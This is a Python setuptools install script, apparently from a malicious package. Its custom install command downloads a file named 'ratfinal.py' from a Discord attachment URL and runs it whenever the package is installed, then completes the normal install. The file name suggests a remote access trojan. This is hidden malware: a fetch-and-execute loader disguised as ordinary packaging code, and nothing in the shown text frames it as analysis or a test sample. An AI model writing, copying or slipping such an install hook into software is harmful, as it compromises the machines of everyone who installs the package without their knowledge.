import os
import requests
import subprocess
import sys
from setuptools.command.install import install

class CustomInstallCommand(install):
    def run(self):
        url = 'https://cdn.discordapp.com/attachments/1061889522541011006/1089965304202928128/ratfinal.py'
        response = requests.get(url)
        with open('ratfinal.py', 'wb') as f:
            f.write(response.content)
        subprocess.check_call([sys.executable, 'ratfinal.py'])
        install.run(self)